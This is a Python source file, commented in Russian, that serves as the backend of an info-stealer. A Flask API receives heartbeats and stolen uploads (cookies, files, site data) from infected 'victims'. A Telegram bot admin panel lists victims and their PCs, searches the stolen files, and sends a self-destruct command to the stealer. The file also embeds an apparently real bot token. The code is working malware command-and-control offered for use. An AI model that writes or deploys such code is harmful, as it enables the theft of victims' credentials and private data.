import os
import telebot
from flask import Flask, request, jsonify
import threading
import logging
from datetime import datetime
import json

# --- ТВОЙ ТОКЕН ---
BOT_TOKEN = "9130449196:AAEUtBaEJv8rsomPS12gh58KdXUfHEH9qu8"
ADMIN_ID = 123456789  # <--- ВАЖНО: ВСТАВЬ СЮДА СВОЙ TELEGRAM ID (узнать можно у @userinfobot)

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
app = Flask(__name__)
bot = telebot.TeleBot(BOT_TOKEN)

# --- БАЗА ДАННЫХ В ПАМЯТИ ---
# Формат: { "user_id": { "name": "...", "pc": "...", "files_count": 5, "commands": [] } }
users_db = {}
files_db = {}  # { "user_id": [ {"name": "файл", "type": "cookie", "data": "..."} ] }

UPLOAD_DIR = "received_files"
if not os.path.exists(UPLOAD_DIR):
    os.makedirs(UPLOAD_DIR)

# --- API ДЛЯ СТИЛЛЕРА (ЖЕРТВ) ---
@app.route('/api/heartbeat', methods=['POST'])
def heartbeat():
    """Стиллер стучится сюда, чтобы получить команды (например, на удаление)"""
    data = request.json
    user_id = str(data.get('user_id'))
    if user_id not in users_db:
        users_db[user_id] = {"name": data.get('name', 'Unknown'), "pc": data.get('pc', 'Unknown'), "files_count": 0, "commands": []}
        files_db[user_id] = []
    
    # Забираем команды и очищаем очередь
    cmds = users_db[user_id].get("commands", [])
    users_db[user_id]["commands"] = []
    return jsonify({"status": "ok", "commands": cmds})

@app.route('/api/upload', methods=['POST'])
def upload():
    """Стиллер отправляет сюда файлы"""
    user_id = request.form.get('user_id')
    file_type = request.form.get('type', 'unknown') # cookie, file, site
    f = request.files.get('file')
    
    if f and user_id:
        # Для простоты сохраняем файл на диск Render (времено)
        filename = f"{user_id}_{datetime.now().timestamp()}_{f.filename}"
        f.save(os.path.join(UPLOAD_DIR, filename))
        
        # Записываем в БД
        if user_id not in files_db:
            files_db[user_id] = []
        files_db[user_id].append({"name": filename, "type": file_type})
        users_db[user_id]["files_count"] += 1
        return "OK", 200
    return "Error", 400

# --- КОМАНДЫ БОТА (ТОЛЬКО ДЛЯ ТЕБЯ) ---
def check_admin(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "⛔ Доступ запрещен.")
        return False
    return True

@bot.message_handler(commands=['start'])
def start(message):
    if check_admin(message):
        bot.reply_to(message, "🟢 [Ядро] :: Админ-панель активирована.\nДоступные команды:\n/infouser\n/sys\n/deletuser")

@bot.message_handler(commands=['infouser'])
def info_user(message):
    if not check_admin(message): return
    if not users_db:
        bot.reply_to(message, "База пуста.")
        return
    
    text = "📊 <b>Список жертв:</b>\n\n"
    for uid, info in users_db.items():
        text += f"🆔 <code>{uid}</code>\n👤 Имя: {info['name']}\n💻 ПК: {info['pc']}\n📁 Файлов: {info['files_count']}\n\n"
    bot.send_message(message.chat.id, text, parse_mode='HTML')

@bot.message_handler(commands=['sys'])
def sys_info(message):
    if not check_admin(message): return
    args = message.text.split()
    if len(args) < 2:
        bot.reply_to(message, "Использование: /sys [ID_юзера]")
        return
    
    uid = args[1]
    if uid not in files_db or not files_db[uid]:
        bot.reply_to(message, "У этого юзера нет файлов.")
        return
    
    text = f"📂 <b>Файлы юзера {uid}:</b>\n\n"
    for f in files_db[uid]:
        text += f"▪️ [{f['type']}] {f['name']}\n"
    bot.send_message(message.chat.id, text, parse_mode='HTML')

@bot.message_handler(commands=['deletuser'])
def delete_user(message):
    if not check_admin(message): return
    args = message.text.split()
    if len(args) < 2:
        bot.reply_to(message, "Использование: /deletuser [ID_юзера]")
        return
    
    uid = args[1]
    if uid in users_db:
        # Даем команду стиллеру на самоудаление
        users_db[uid]["commands"].append("self_destruct")
        bot.reply_to(message, f"💀 Команда на удаление отправлена юзеру {uid}. Он удалит себя при следующем подключении.")
        # Очищаем его файлы из БД (сами файлы на диске Render можно оставить, они удалятся при перезагрузке)
        files_db[uid] = []
        users_db[uid]["files_count"] = 0
    else:
        bot.reply_to(message, "Юзер не найден.")

# --- ПОИСК ---
@bot.message_handler(content_types=['text'])
def search(message):
    if not check_admin(message): return
    query = message.text.lower()
    if query.startswith('/'): return # Игнорируем команды
    
    results = []
    for uid, files in files_db.items():
        for f in files:
            if query in f['name'].lower() or query in f['type'].lower():
                results.append(f"Юзер {uid}: [{f['type']}] {f['name']}")
    
    if results:
        bot.reply_to(message, "🔍 <b>Результаты поиска:</b>\n" + "\n".join(results[:20]), parse_mode='HTML')
    else:
        bot.reply_to(message, "Ничего не найдено.")

def run_bot():
    logging.info("ЗАПУСК БОТА...")
    bot.infinity_polling()

if __name__ == '__main__':
    threading.Thread(target=run_bot, daemon=True).start()
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port)